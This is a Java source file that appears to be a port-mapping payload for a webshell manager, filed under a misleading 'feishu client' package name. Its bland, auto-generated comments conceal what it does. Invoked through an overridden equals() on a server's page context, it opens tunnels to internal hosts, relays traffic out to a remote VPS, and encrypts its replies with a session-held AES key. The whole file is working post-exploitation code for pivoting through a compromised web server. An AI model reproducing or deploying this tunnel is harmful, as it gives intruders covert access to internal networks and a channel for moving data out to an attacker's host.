package com.feishu.client.payload.java;

import com.unboundid.util.StaticUtils;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.lang.reflect.Method;
import java.net.InetSocketAddress;
import java.nio.ByteBuffer;
import java.nio.channels.SocketChannel;
import java.util.Arrays;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.Map;
import java.util.Random;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import com.feishu.client.core.AppConstants;

public class PortMap implements Runnable {
    public static String action;
    public static String targetIP;
    public static String targetPort;
    public static String socketHash;
    public static String remoteIP;
    public static String remotePort;
    public static String extraData;
    private Object Request;
    private Object Response;
    private Object Session;
    String localKey;
    String remoteKey;
    String type;
    Object httpSession;

    /**
     * 作为入口方法接收上下文并触发结果写出。
     *
     * @param obj obj 参数
     * @return 处理后的结果数据
     */
    public boolean equals(Object obj) {
        Map<String, String> result = new HashMap<>();
        try {
            try {
                fillContext(obj);
                String localSessionKey = "local_" + targetIP + "_" + targetPort + "_" + socketHash;
                if (action.equals("createLocal")) {
                    createTunnel(localSessionKey);
                } else if (action.equals("read")) {
                    byte[] data = doRead(localSessionKey);
                    result.put("status", "success");
                    result.put("msg", base64encode(data));
                } else if (action.equals("write")) {
                    doWrite(localSessionKey);
                    result.put("status", "success");
                    result.put("msg", "ok");
                } else if (action.equals("closeLocal")) {
                    closeLocal();
                    result.put("status", "success");
                    result.put("msg", "ok");
                } else if (action.equals("createRemote")) {
                    new Thread(new PortMap(this.localKey, this.remoteKey, AppConstants.ACTION_CREATE, this.Session)).start();
                    result.put("status", "success");
                    result.put("msg", "ok");
                } else if (action.equals("closeRemote")) {
                    sessionSetAttribute(this.Session, "remoteRunning", false);
                    Enumeration attributeNames = sessionGetAttributeNames(this.Session);
                    while (attributeNames.hasMoreElements()) {
                        String attrName = attributeNames.nextElement().toString();
                        if (attrName.startsWith("remote")) {
                            sessionRemoveAttribute(this.Session, attrName);
                        }
                    }
                    result.put("status", "success");
                    result.put("msg", "ok");
                }
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    write.invoke(so, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                    return true;
                } catch (Exception e) {
                    e.printStackTrace();
                    return true;
                }
            } catch (Exception e2) {
                e2.printStackTrace();
                result.put("status", "fail");
                result.put("msg", e2.getMessage());
                try {
                    Object so2 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write2 = so2.getClass().getMethod("write", byte[].class);
                    write2.invoke(so2, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so2.getClass().getMethod("flush", new Class[0]).invoke(so2, new Object[0]);
                    so2.getClass().getMethod("close", new Class[0]).invoke(so2, new Object[0]);
                    return true;
                } catch (Exception e3) {
                    e3.printStackTrace();
                    return true;
                }
            }
        } catch (Throwable th) {
            try {
                Object so3 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write3 = so3.getClass().getMethod("write", byte[].class);
                write3.invoke(so3, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                so3.getClass().getMethod("flush", new Class[0]).invoke(so3, new Object[0]);
                so3.getClass().getMethod("close", new Class[0]).invoke(so3, new Object[0]);
            } catch (Exception e4) {
                e4.printStackTrace();
            }
            throw th;
        }
    }

    /**
     * 创建 createTunnel 相关数据或状态。
     *
     * @param localSessionKey localSessionKey 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void createTunnel(String localSessionKey) throws Exception {
        String target = targetIP;
        int port = Integer.parseInt(targetPort);
        SocketChannel socketChannel = SocketChannel.open();
        socketChannel.connect(new InetSocketAddress(target, port));
        socketChannel.configureBlocking(false);
        sessionSetAttribute(this.Session, localSessionKey, socketChannel);
    }

    /**
     * 处理 doRead 业务逻辑。
     *
     * @param localSessionKey localSessionKey 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] doRead(String localSessionKey) throws Exception {
        int length;
        SocketChannel socketChannel = (SocketChannel) sessionGetAttribute(this.Session, localSessionKey);
        if (socketChannel == null) {
            createTunnel(localSessionKey);
        }
        socketChannel.configureBlocking(false);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ByteBuffer buf = ByteBuffer.allocate(512);
        int i = socketChannel.read(buf);
        while (true) {
            length = i;
            if (length <= 0) {
                break;
            }
            byte[] data = Arrays.copyOfRange(buf.array(), 0, length);
            buf.clear();
            bos.write(data);
            i = socketChannel.read(buf);
        }
        if (length == -1) {
            socketChannel.close();
            createTunnel(localSessionKey);
        }
        return bos.toByteArray();
    }

    /**
     * 处理 doWrite 业务逻辑。
     *
     * @param localSessionKey localSessionKey 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void doWrite(String localSessionKey) throws Exception {
        SocketChannel socketChannel = (SocketChannel) sessionGetAttribute(this.Session, localSessionKey);
        if (socketChannel == null) {
            createTunnel(localSessionKey);
        }
        byte[] extraDataByte = base64decode(extraData);
        ByteBuffer buf = ByteBuffer.allocate(extraDataByte.length);
        buf.clear();
        buf.put(extraDataByte);
        buf.flip();
        while (buf.hasRemaining()) {
            socketChannel.write(buf);
        }
    }

    /**
     * 关闭 closeLocal 相关数据或状态。
     *
     */
    private void closeLocal() {
        Enumeration attributeNames = sessionGetAttributeNames(this.Session);
        while (attributeNames.hasMoreElements()) {
            String attrName = attributeNames.nextElement().toString();
            if (attrName.startsWith("local_")) {
                sessionRemoveAttribute(this.Session, attrName);
            }
        }
    }

    public PortMap(String localKey, String remoteKey, String type, Object session) {
        this.localKey = localKey;
        this.remoteKey = remoteKey;
        this.httpSession = session;
        this.type = type;
    }

    public PortMap() {
    }

    /**
     * 运行 run 相关数据或状态。
     *
     */
    @Override // java.lang.Runnable
    public void run() {
        if (this.type.equals(AppConstants.ACTION_CREATE)) {
            sessionSetAttribute(this.httpSession, "remoteRunning", true);
            while (((Boolean) sessionGetAttribute(this.httpSession, "remoteRunning")).booleanValue()) {
                try {
                    String target = targetIP;
                    int port = Integer.parseInt(targetPort);
                    String vps = remoteIP;
                    int vpsPort = Integer.parseInt(remotePort);
                    SocketChannel remoteSocketChannel = SocketChannel.open();
                    remoteSocketChannel.connect(new InetSocketAddress(vps, vpsPort));
                    String remoteKey = "remote_remote_" + remoteSocketChannel.socket().getLocalPort() + "_" + targetIP + "_" + targetPort;
                    sessionSetAttribute(this.httpSession, remoteKey, remoteSocketChannel);
                    remoteSocketChannel.configureBlocking(true);
                    SocketChannel localSocketChannel = SocketChannel.open();
                    localSocketChannel.connect(new InetSocketAddress(target, port));
                    localSocketChannel.configureBlocking(true);
                    String localKey = "remote_local_" + localSocketChannel.socket().getLocalPort() + "_" + targetIP + "_" + targetPort;
                    sessionSetAttribute(this.httpSession, localKey, localSocketChannel);
                    new Thread(new PortMap(localKey, remoteKey, "read", this.httpSession)).start();
                    new Thread(new PortMap(localKey, remoteKey, "write", this.httpSession)).start();
                } catch (Exception e) {
                    try {
                        Thread.sleep(3000L);
                    } catch (InterruptedException interruptedException) {
                        interruptedException.printStackTrace();
                    }
                }
            }
            return;
        }
        if (this.type.equals("read")) {
            while (((Boolean) sessionGetAttribute(this.httpSession, "remoteRunning")).booleanValue()) {
                try {
                    SocketChannel localSocketChannel2 = (SocketChannel) sessionGetAttribute(this.httpSession, this.localKey);
                    SocketChannel remoteSocketChannel2 = (SocketChannel) sessionGetAttribute(this.httpSession, this.remoteKey);
                    ByteBuffer buf = ByteBuffer.allocate(512);
                    OutputStream so = remoteSocketChannel2.socket().getOutputStream();
                    for (int bytesRead = localSocketChannel2.read(buf); bytesRead > 0; bytesRead = localSocketChannel2.read(buf)) {
                        so.write(buf.array(), 0, bytesRead);
                        so.flush();
                        buf.clear();
                    }
                    so.flush();
                    so.close();
                } catch (IOException e2) {
                    try {
                        Thread.sleep(10L);
                    } catch (Exception e3) {
                    }
                }
            }
            return;
        }
        if (this.type.equals("write")) {
            while (((Boolean) sessionGetAttribute(this.httpSession, "remoteRunning")).booleanValue()) {
                try {
                    SocketChannel localSocketChannel3 = (SocketChannel) sessionGetAttribute(this.httpSession, this.localKey);
                    SocketChannel remoteSocketChannel3 = (SocketChannel) sessionGetAttribute(this.httpSession, this.remoteKey);
                    ByteBuffer buf2 = ByteBuffer.allocate(512);
                    OutputStream so2 = localSocketChannel3.socket().getOutputStream();
                    for (int bytesRead2 = remoteSocketChannel3.read(buf2); bytesRead2 > 0; bytesRead2 = remoteSocketChannel3.read(buf2)) {
                        so2.write(buf2.array(), 0, bytesRead2);
                        so2.flush();
                        buf2.clear();
                    }
                    so2.flush();
                    so2.close();
                } catch (IOException e4) {
                    try {
                        Thread.sleep(10L);
                    } catch (Exception e5) {
                    }
                }
            }
        }
    }

    /**
     * 处理 base64decode 业务逻辑。
     *
     * @param text text 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] base64decode(String text) throws Exception {
        String version = System.getProperty("java.version");
        byte[] result = null;
        try {
            if (version.compareTo("1.9") >= 0) {
                getClass();
                Class<?> cls = Class.forName("java.util.Base64");
                Object Decoder = cls.getMethod("getDecoder", null).invoke(cls, null);
                result = (byte[]) Decoder.getClass().getMethod("decode", String.class).invoke(Decoder, text);
            } else {
                getClass();
                Object Decoder2 = Class.forName("sun.misc.BASE64Decoder").newInstance();
                result = (byte[]) Decoder2.getClass().getMethod("decodeBuffer", String.class).invoke(Decoder2, text);
            }
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 填充 fillContext 相关数据或状态。
     *
     * @param obj obj 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map<String, Object> objMap = (Map) obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    /**
     * 处理 sessionGetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @return 处理后的结果数据
     */
    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 sessionSetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @param value value 参数
     */
    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception e) {
        }
    }

    /**
     * 处理 sessionGetAttributeNames 业务逻辑。
     *
     * @param session session 参数
     * @return 处理后的结果数据
     */
    private Enumeration sessionGetAttributeNames(Object session) {
        Enumeration result = null;
        try {
            result = (Enumeration) session.getClass().getMethod("getAttributeNames", new Class[0]).invoke(session, new Object[0]);
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 sessionRemoveAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     */
    private void sessionRemoveAttribute(Object session, String key) {
        try {
            session.getClass().getMethod("removeAttribute", new Class[0]).invoke(session, key);
        } catch (Exception e) {
        }
    }

    /**
     * 处理 doOutPut 业务逻辑。
     *
     * @param response response 参数
     * @param data data 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void doOutPut(Object response, byte[] data) throws Exception {
        Object so = response.getClass().getMethod("getOutputStream", new Class[0]).invoke(response, new Object[0]);
        Method write = so.getClass().getMethod("write", byte[].class);
        write.invoke(so, data);
        so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
        so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
    }

    /**
     * 获取 getMagic 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; i++) {
            buf[i] = (byte) random.nextInt(256);
        }
        return buf;
    }

    /**
     * 加密 Encrypt 相关数据或状态。
     *
     * @param bs bs 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, AppConstants.AES_ALGORITHM);
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        bos.write(getMagic());
        return bos.toByteArray();
    }

    /**
     * 构建 buildJson 相关数据或状态。
     *
     * @param entity entity 参数
     * @param encode encode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                if (version.compareTo("1.9") >= 0) {
                    getClass();
                    Class<?> cls = Class.forName("java.util.Base64");
                    Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
                    value = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, value.getBytes("UTF-8"));
                } else {
                    getClass();
                    Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
                    value = ((String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, value.getBytes("UTF-8"))).replace(StaticUtils.EOL_LF, "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    /**
     * 处理 base64encode 业务逻辑。
     *
     * @param content content 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private static String base64encode(byte[] content) throws Exception {
        String result;
        String version = System.getProperty("java.version");
        if (version.compareTo("1.9") >= 0) {
            Class<?> cls = Class.forName("java.util.Base64");
            Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
            result = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, content);
        } else {
            Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
            String result2 = (String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, content);
            result = result2.replace(StaticUtils.EOL_LF, "").replace("\r", "");
        }
        return result;
    }
}
